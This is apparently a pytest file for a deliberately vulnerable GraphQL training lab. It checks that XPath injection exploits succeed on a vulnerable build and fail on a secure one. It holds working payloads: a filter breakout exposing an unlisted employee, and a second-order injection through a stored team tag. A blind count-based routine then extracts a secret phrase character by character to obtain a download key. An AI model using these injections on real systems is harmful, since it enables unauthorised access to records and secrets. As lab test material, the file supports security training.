"""The Very Hard and Insane GraphQL labs of the people service (PLAN §14): GQL-VH-04 ``employeeSearch(where)`` and
GQL-INS-04 directory cards to a Board pack. Each whole exploit or chain works on the vulnerable build, every injection
step is blocked on the secure build, and the legitimate requests give the same results in both builds.

The portal calls one operation per resolved field with ``params = {"args": …, "parent": …}``; the Directory card
page calls ``cards.mine``."""
from __future__ import annotations

from conftest import JORDAN, NINA, SEEDS

SEARCH = "graphql-vh-nested-employee-filter"
CARDS = "graphql-ins-directory-card-tag"
PACK = "BP-REM-2026-12"
PHRASE = f"//*[@id='{PACK}']/@*[last()]"
PHRASE_ALPHABET = "abcdefghijkmnpqrstuvwxyz23456789"
NAME_ALPHABET = "abcdefghijklmnopqrstuvwxyz-"


def field(svc, op: str, actor=JORDAN, **args) -> dict:
    return svc.op(op, actor, args=args, parent=None)


def data(reply: dict):
    assert reply["ok"] is True, reply
    return reply["result"]["data"]


def error(reply: dict) -> dict:
    assert reply["ok"] is False, reply
    return reply["error"]


def ids(rows) -> list[str]:
    return [row["id"] for row in rows]


# ------------------------------------------------------------------------------ GQL-VH-04 employee search
def search(svc, *alternatives, **codes) -> dict:
    where = dict(codes)
    if alternatives:
        where["or"] = list(alternatives)
    return field(svc, "gql.employee_search", where=where)


def title(test: str, value: str) -> dict:
    return {"title": {test: value}}


def test_employee_search_parity(svc, mode):
    svc.prepare(SEARCH, mode)
    analysts = data(search(svc, title("contains", "analyst"), department="OPS", office="MAN"))
    assert "E1104" in ids(analysts) and all(e["departmentCode"] == "OPS" and e["site"] == "MAN" for e in analysts)
    assert data(search(svc, title("contains", "ANALYST"), department="OPS", office="MAN")) == analysts
    planners = data(search(svc, title("equals", "capacity planner"), title("equals", "operations coordinator"),
                           department="OPS"))
    assert {e["title"] for e in planners} == {"Capacity Planner", "Operations Coordinator"}
    itil = data(search(svc, {"skill": {"equals": "itil 4"}, "title": {"contains": "analyst"}}, department="OPS"))
    assert "E1104" in ids(itil) and all("Analyst" in e["title"] for e in itil)
    everyone = data(search(svc, office="TOR"))
    assert everyone and all(e["site"] == "TOR" for e in everyone)
    assert data(search(svc, title("contains", "counsel"))) and "E1197" not in ids(data(search(svc, title("contains",
                                                                                                          "counsel"))))
    for bad, message in ((search(svc, title("contains", "x" * 33)), "32 characters"),
                         (search(svc, {"title": {"equals": "a", "contains": "b"}}), "one of equals or contains"),
                         (search(svc, {}), "title or a skill"),
                         (search(svc, *[title("contains", "a")] * 6), "at most 5"),
                         (search(svc, department="PAYROLL"), "not a valid code"),
                         (field(svc, "gql.employee_search", where="OPS"), "where must be an object")):
        assert error(bad)["kind"] == "validation" and message in error(bad)["message"], bad


BREAKOUT = "zz'))) or (((@listed='false"


def test_employee_search_exploit_vulnerable(svc):
    svc.prepare(SEARCH, "vulnerable")
    assert error(search(svc, title("contains", "x'")))["kind"] == "query_error"
    assert data(search(svc, title("equals", "x'"))) == []                    # equals is bound
    assert data(search(svc, {"skill": {"contains": "x'"}})) == []           # so are skills
    inside = data(search(svc, title("contains", "x')) or (('a'='a")))       # still inside the listed check
    assert inside and "E1197" not in ids(inside)
    assert data(search(svc, title("contains", "zz'))) or (((@id='E1197"))) == []   # the value is case-folded
    assert len(BREAKOUT) <= 32
    reply = search(svc, title("contains", BREAKOUT))
    found = data(reply)
    assert "E1197" in ids(found) and {e["displayName"] for e in found} >= {"Zara Haddad"}
    assert "E1197" in reply["meta"]["selected"] and "'zz'))) or (((@listed='false')))]" in reply["meta"]["expression"]


def test_employee_search_blocked_secure(svc):
    svc.prepare(SEARCH, "secure")
    for payload in ("x'", BREAKOUT, "x')) or (('a'='a"):
        reply = search(svc, title("contains", payload))
        assert data(reply) == [] and reply["meta"]["selected"] == [], payload
    assert "contains(translate(title,'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),$v0)" in \
        search(svc, title("contains", "analyst"))["meta"]["expression"]


# ------------------------------------------------------------------------------ GQL-INS-04 directory cards
def card_page(svc, actor=JORDAN) -> dict:
    reply = svc.op("cards.mine", actor)
    assert reply["ok"] is True, reply
    return reply["result"]


def set_tag(svc, tag: str) -> dict:
    return field(svc, "gql.update_directory_card", input={"teamTag": tag})


def test_directory_cards_parity(svc, mode):
    svc.prepare(CARDS, mode)
    card = data(field(svc, "gql.directory_card"))
    assert card["teamTag"] == "Operations (Manchester)" and card["displayName"] == "Jordan Reyes"
    assert card_page(svc) == {"card": card, "team_mates": 14}
    updated = data(field(svc, "gql.update_directory_card",
                         input={"statusMessage": "On leave until 5 January", "pronouns": "they/them"}))
    assert updated["statusMessage"] == "On leave until 5 January" and updated["teamTag"] == card["teamTag"]
    assert data(set_tag(svc, "Service Delivery (Manchester)"))["teamTag"] == "Service Delivery (Manchester)"
    assert card_page(svc)["team_mates"] == 8
    assert error(field(svc, "gql.update_directory_card", input={"desk": "x" * 21}))["kind"] == "validation"
    assert error(field(svc, "gql.update_directory_card", input={}))["kind"] == "validation"
    packs = data(field(svc, "gql.board_packs"))
    assert [p["id"] for p in packs] == ["BP-NOM-2027-01", PACK, "BP-AUD-2026-11"]
    assert [p["status"] for p in packs] == ["in preparation", "distributed", "archived"]
    wrong = field(svc, "gql.board_pack", id=PACK, distributionPhrase="aaaaaaaa")
    assert error(wrong)["kind"] == "invalid_code"
    assert error(field(svc, "gql.board_pack", id="BP-AUD-2026-11", distributionPhrase="x"))["kind"] == "validation"
    assert error(field(svc, "gql.board_pack", id="BP-X", distributionPhrase="x"))["kind"] == "not_found"
    assert error(svc.op("cards.mine", {"id": "PA-0023", "kind": "customer"}))["kind"] == "forbidden"
    nina = svc.op("cards.mine", NINA)["result"]
    assert nina["card"]["teamTag"] == "Service Delivery (Manchester)" and nina["team_mates"] == 8


def count_of(svc, number_expr: str) -> int:
    """One question: store a team tag that makes the team-mates count equal ``number_expr``, then load the page."""
    data(set_tag(svc, f"x' or position()<=({number_expr}) or 'a'='b"))
    return card_page(svc)["team_mates"]


def read(svc, string_expr: str, alphabet: str) -> str:
    length = count_of(svc, f"string-length({string_expr})")
    return "".join(alphabet[count_of(svc, f"string-length(substring-before('#{alphabet}',"
                                          f"substring({string_expr},{i},1)))") - 1]
                   for i in range(1, length + 1))


def test_directory_card_chain_vulnerable(svc):
    svc.prepare(CARDS, "vulnerable")
    stored = data(set_tag(svc, "x' or 1=1 or 'a'='b"))
    assert stored["teamTag"] == "x' or 1=1 or 'a'='b"                       # stored as typed (step 2)
    assert card_page(svc)["team_mates"] == 127                              # every card (step 3: second-order)
    data(set_tag(svc, "x' or 1=2 or 'a'='b"))
    assert card_page(svc)["team_mates"] == 0
    data(set_tag(svc, "x' or ("))
    assert card_page(svc)["team_mates"] is None                              # a broken tag: the count is not shown
    assert count_of(svc, "count(//secretariat)+5") == 5                      # the key's section is not in the copy
    name = read(svc, f"name({PHRASE})", NAME_ALPHABET)
    assert name == "distribution-phrase"
    phrase = read(svc, PHRASE, PHRASE_ALPHABET)
    assert phrase == SEEDS[CARDS]["distribution_phrase"]
    reply = field(svc, "gql.board_pack", id=PACK, distributionPhrase=phrase)
    assert data(reply)["downloadKey"] == SEEDS[CARDS]["pack_key"] and reply["meta"]["selected"] == [PACK]


def test_directory_card_chain_blocked_secure(svc):
    svc.prepare(CARDS, "secure")
    for tag in ("x' or 1=1 or 'a'='b", "x' or position()<=(3) or 'a'='b"):
        assert error(set_tag(svc, tag))["kind"] == "validation"
    assert card_page(svc)["team_mates"] == 14
    # A tag stored before the patch is evaluated as a value, not as part of the query.
    svc.prepare(CARDS, "vulnerable")
    data(set_tag(svc, "x' or 1=1 or 'a'='b"))
    svc.mode(CARDS, "secure")
    reply = svc.op("cards.mine", JORDAN)
    assert reply["result"]["team_mates"] == 0 and "$tag" in reply["meta"]["expression"]
